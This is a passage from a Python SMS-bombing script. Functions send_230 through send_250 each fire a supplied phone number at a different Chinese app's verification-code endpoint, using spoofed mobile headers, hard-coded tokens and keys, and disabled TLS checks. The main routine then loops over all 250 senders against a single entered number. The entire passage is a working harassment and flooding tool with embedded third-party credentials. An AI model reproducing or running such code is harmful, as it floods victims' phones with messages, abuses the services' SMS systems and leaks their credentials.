    v12 = {'User-Agent': 'GdClient/10.1.17 Android/14 FuntouchOS/4 GdNetwork/1.0.7', 'Authentication': 'Basic eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiIxMjAwMDMiLCJkYXRhIjoia21SaFplcmxHaXUvSWtOakpqU0JkWTBsTHNNRUxJa0Y1SzhFMmttTmErdENTNGloWVBrTEZlaGpiL01DbE5KOWpxYThtYlAycm9nWTgzUXd6VVFHQVA2L3VIbzF6MUs3cXRyVGdqVHBwUjZHck16SFRsY3ByVDFMQkFmUzlHTlFDSDk1NCtQMzJ1RWNJelJka1JUZmZnPT0iLCJleHAiOjE3OTA4MjU3NTR9.LsMkdZ2UTqmj4FLWC7lBbImcFvfYnXV2jmopAutkfRo', 'ApiVersion': '300', 'X-Requested-Extend': '{"apiConfigVersion":"300","appStore":"vivo","appVersion":"300","phoneBrand":"vivo","appScheme":"gaodunapp","deviceId":"2759a8e24eb8b31a4b8194c885e3392a6","appChannel":"vivo","appChannelName":"android"}', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'apigateway.gaodun.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'clientType': 'Android', 'languageType': 'CH', 'phone': phone, 'sessionId': 'Q2X3GJP7H50woiyiszeg7xa36360efdt9i7bjc6vzmgms', 'source': '130111', 'tpl': '', 'version': 'v2'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_230(phone):
    v11 = 'https://qingyueyuroom.com/admin/common/sendSMSCode'
    v12 = {'isToken': 'false', 'type': 'web', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Host': 'qingyueyuroom.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v14 = {'phone': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_231(phone):
    v11 = 'http://115.239.253.124:8090/api/Users/GetPhoneCode'
    v12 = {'uapp': '1', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Host': '115.239.253.124:8090', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v14 = {'phoneNum': phone}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_232(phone):
    v11 = 'https://www.sd-yts.com/api/auth/sms'
    v12 = {'token': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'www.sd-yts.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_233(phone):
    v11 = 'https://api.laihuies.com/api/sms/sendLogin2.0'
    v12 = {'Authorization': '', 'SystemType': '3', 'platform': 'android', 'Content_type': 'application/json', 'charset': 'UTF-8', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'api.laihuies.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.0'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_234(phone):
    v11 = 'https://abc.xytxes.com/index.php/publics/api.sms/sendCode'
    v14 = {'type': 'register', 'mobile': phone}
    v12 = {'Host': 'abc.xytxes.com', 'Connection': 'keep-alive', 'deviceId': '17914476577222953517', 'uiType': 'uniapp', 'language': 'zh-CN', 'platform': 'android', 'source': 'lzapp', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Accept': '*/*', 'X-Requested-With': 'com.xytxes', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://abc.xytxes.com/pages/member/passport/register', 'Accept-Encoding': 'gzip, deflate', 'Accept-Language': 'zh,en-US;q=0.9,en;q=0.8'}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_235(phone):
    v11 = 'https://s8wy6.jinanweiyu.top/api/code/sms'
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36', 'Connection': 'Keep-Alive', 'Charset': 'UTF-8', 'Accept-Encoding': 'gzip', 'Accept': '*/*', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 's8wy6.jinanweiyu.top'}
    v15 = {'deviceId': '07db0aef57d4455eacf056afc01a7dd7', 'phone': phone}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_236(phone):
    v11 = 'https://gzlkzg.com/api/v1/auth/sms/send'
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'gzlkzg.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phone': phone, 'scene': 'login'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_237(phone):
    v11 = 'http://gxsjl.ge-xing.cn:32004/api/v1/video/sendMessageCode'
    v14 = {'phone': phone}
    v12 = {'accessToken': '', 'Host': 'gxsjl.ge-xing.cn:32004', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.0'}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_238(phone):
    v11 = 'https://mall.hbyuanjiao.cn/api/wanlshop/sms/send'
    v12 = {'Sign': 'ec2a7ab3f8256de62bf8e19af05bcd96', 'Accept-Language': 'zh-CN,zh;q=0.9', 'App-Client': 'app-wanlshop', 'uuid': '7c4f393251db4a4e9934316325dd9850', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'mall.hbyuanjiao.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'event': 'register', 'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_239(phone):
    v11 = 'https://dazi.zhenshidazi.cn/tiezi/sms/code'
    v14 = {'mobile': phone}
    v12 = {'Authorization': '', 'AppId': 'wx1f3b590b7a1b8668', 'deviceId': 'AD4B9CEAF354F311C784C75682052823', 'platform': 'app', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Host': 'dazi.zhenshidazi.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_240(phone):
    v11 = 'https://app.lxz2022.com/tools/submit_ajax.ashx'
    v14 = {'action': 'user_verify_smscode', 'site': 'mobile'}
    v12 = {'Host': 'app.lxz2022.com', 'Connection': 'keep-alive', 'Accept': 'application/json', 'X-Requested-With': 'XMLHttpRequest', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36  XiaoMi/MiuiBrowser/10.8.1 LT-APP/48/124/YM-RT/', 'Content-Type': 'application/x-www-form-urlencoded', 'Origin': 'https://app.lxz2022.com', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://app.lxz2022.com/register.aspx', 'Accept-Encoding': 'gzip, deflate', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': 'dt_cookie_url_referrer=%2fusercenter.aspx%3faction%3dindex'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, params=v14, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_241(phone):
    v11 = 'https://api.ufans.cn/sharkc-app/check-phone'
    v14 = {'phone': phone}
    v12 = {'X-Client-Device': 'vivo|iPA2375|2', 'X-App-Version': '2.0.45', 'platform': 'app', 'X-API-Version': '2.0.0', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Host': 'api.ufans.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_242(phone):
    v11 = 'https://www.znzhixun.com/api/user/sms/verify-code'
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'www.znzhixun.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': int(phone), 'type': 1}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_243(phone):
    v11 = 'https://golfapi.gibbous.net/user/centre/app/loginCode'
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'golfapi.gibbous.net', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'phone': phone, 'language': 'zh-Hans', 'token': '', 'sessionId': str(uuid.uuid4()), 'longitude': 117.90034, 'latitude': 25.123008, 'appId': 'wx9251d1d96cf26e0f'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_244(phone):
    v11 = 'https://m-api.ethank.com.cn/c/api/member/sms/send'
    v12 = {'pagechannel': '2', 'tagversion': '7.77.1', 'User-Agent': 'xinlimei/7.77.1 (Android 14; vivo iPA2375 Build/UP1A.231005.007)', 'deviceid': '197593b844370ce7adf3985123c81b89c122629a7e443ff70700866f66279391d', 'accept-encoding': 'gzip', 'sourcetype': 'MC1687944310642224681', 'mid': 'MC1687944310642224681', 'brandcode': 'BC1687944310640371501', 'content-type': 'application/json', 'authtype': '12', 'app-os': 'android', 'deployversion': 'app-20260917', 'token': '', 'app-build-code': '7077001', 'os-version': '14', 'devicetype': '1', 'sourcetypevalue': '1001', 'Host': 'm-api.ethank.com.cn', 'app-model': 'iPA2375', 'app-version': '7.77.1', 'requestid': uuid.uuid4().hex}
    v15 = {'mobile': phone, 'scene': 'LOGIN', 'pageChannel': 2}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_245(phone):
    v11 = 'https://api.douzhenti.cn/rest/dz/c/api/send_code'
    v12 = {'is_under_age_mode': 'false', 'os': 'Android', 'from': 'app', 'version': '1.4.13', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'api.douzhenti.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_246(phone):
    v11 = 'https://test.csyplm.top/test/app-api/login/auth/send-sms-code-app'
    v12 = {'Authorization': '', 'traceId': uuid.uuid4().hex, 'clientId': '104', 'requestId': uuid.uuid4().hex, 'downloadSource': '4', 'deviceInfoId': 'AD4B9CEAF354F311C784C75682052823', 'terminal': '31', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'test.csyplm.top', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'scene': 1}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_247(phone):
    v11 = 'https://www.icitycloud.com.cn/digicity/app/userinfo/icityuserlogin/sendmsgsecond.html'
    v12 = {'device': 'Android', 'isLogin': 'false', 'service_code': '8bf8888694f945a586858a9da5c2aa3d', 'app_number': '9ba36d0551024d70871bebe7cc0abe76', 'app_code': '234', 'region_city_id': '421200', 'user_unique_code': '', 'apiKey': '9OMWfm[!`mvv', 'version': '2.9.1', 'sign': '1', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'www.icitycloud.com.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.11.0'}
    v15 = {'phone': phone, 'type': '5', 'platform_type': '234'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_248(phone):
    v11 = 'https://cms.sctvcloud.com:37443/api/oauth/client/anno/authcode'
    v12 = {'Authorization': 'Basic c2N0dl91aTpzY3R2X3VpX3NlY3JldA==', 'tenant': 'YTM0Mjc=', 'timestamp': '1791621197335', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'cms.sctvcloud.com:37443', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.11.0'}
    v15 = {'phone': phone, 'authCodeType': 'register', 'tenant': 'YTM0Mjc='}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_249(phone):
    v11 = 'https://gateway.secsbrain.cn/sms/send'
    v12 = {'ctype': 'android', 'X-Device-Id': 'AD4B9CEAF354F311C784C75682052823', 'platform': 'android', 'cid': '2fa49c443c7d624043d85f1858398c52', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'gateway.secsbrain.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'channel': phone, 'appId': 11, 'sendType': '1008'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_250(phone):
    v11 = 'http://139.199.220.88:49080/app-api/member/auth/send-sms-code'
    v12 = {'tenant-id': '1', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': '139.199.220.88:49080', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'scene': 1}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass
if __name__ == '__main__':
    phone = input('请输入手机号: ').strip()
    if not phone.isdigit() or len(phone) != 11:
        print('手机号格式错误')
        exit(1)
    senders = [send_001, send_002, send_003, send_004, send_005, send_006, send_007, send_008, send_009, send_010, send_011, send_012, send_013, send_014, send_075, send_016, send_017, send_018, send_019, send_020, send_021, send_022, send_023, send_024, send_025, send_026, send_027, send_028, send_029, send_030, send_031, send_032, send_033, send_034, send_035, send_036, send_037, send_038, send_039, send_062, send_041, send_042, send_043, send_044, send_045, send_046, send_064, send_048, send_049, send_050, send_051, send_052, send_053, send_054, send_055, send_056, send_057, send_058, send_059, send_060, send_061, send_062, send_063, send_064, send_065, send_066, send_067, send_068, send_069, send_070, send_071, send_072, send_073, send_074, send_075, send_076, send_077, send_078, send_079, send_080, send_081, send_082, send_083, send_084, send_085, send_086, send_087, send_088, send_089, send_090, send_091, send_092, send_093, send_094, send_095, send_101, send_196, send_098, send_099, send_100, send_101, send_102, send_103, send_104, send_105, send_106, send_107, send_108, send_109, send_110, send_111, send_112, send_113, send_114, send_115, send_116, send_117, send_118, send_119, send_120, send_121, send_122, send_123, send_124, send_125, send_126, send_127, send_128, send_129, send_130, send_211, send_132, send_133, send_134, send_135, send_136, send_137, send_138, send_139, send_140, send_141, send_142, send_172, send_144, send_145, send_146, send_147, send_148, send_149, send_150, send_151, send_152, send_153, send_154, send_155, send_156, send_157, send_158, send_159, send_160, send_161, send_162, send_163, send_164, send_165, send_166, send_167, send_168, send_169, send_170, send_171, send_172, send_173, send_174, send_175, send_176, send_177, send_178, send_179, send_180, send_181, send_182, send_183, send_184, send_185, send_186, send_198, send_188, send_189, send_190, send_191, send_192, send_193, send_194, send_195, send_196, send_197, send_198, send_199, send_200, send_201, send_202, send_203, send_204, send_205, send_206, send_207, send_208, send_209, send_210, send_211, send_212, send_213, send_214, send_215, send_216, send_217, send_218, send_219, send_220, send_221, send_222, send_223, send_224, send_225, send_226, send_227, send_228, send_229, send_230, send_231, send_232, send_233, send_234, send_235, send_236, send_237, send_238, send_239, send_240, send_241, send_242, send_243, send_244, send_245, send_246, send_247, send_248, send_249, send_250]
    total = len(senders)
    for index, func in enumerate(senders, 1):
        print(f'[{index}/{total}] 发送中...', end=' ', flush=True)
        try:
            func(phone)
            print('✓')
        except Exception:
            print('✗')
        time.sleep(0.1)
    print('\nTa祝你们天天开心！')
